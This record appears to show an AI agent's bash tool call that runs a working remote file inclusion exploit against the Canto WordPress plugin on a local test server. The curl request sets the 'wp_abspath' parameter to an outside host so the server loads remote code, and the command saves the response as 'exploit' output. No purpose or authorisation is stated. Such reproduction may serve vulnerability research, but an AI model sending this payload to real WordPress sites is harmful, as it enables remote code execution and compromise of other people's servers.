# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"curl -s -i -m 20 --get 'http://127.0.0.1:32943/wp-content/plugins/canto/includes/lib/get.php' --data-urlencode 'wp_abspath=http://172.133.0.1:8899' --data-urlencode 'subdomain=x' --data-urlencode 'app_api=y' \u003e /tmp/rfi/exploit_resp.txt; cat /tmp/rfi/exploit_resp.txt","identifier":"capture_exploit_packets","timeout":40}}
```

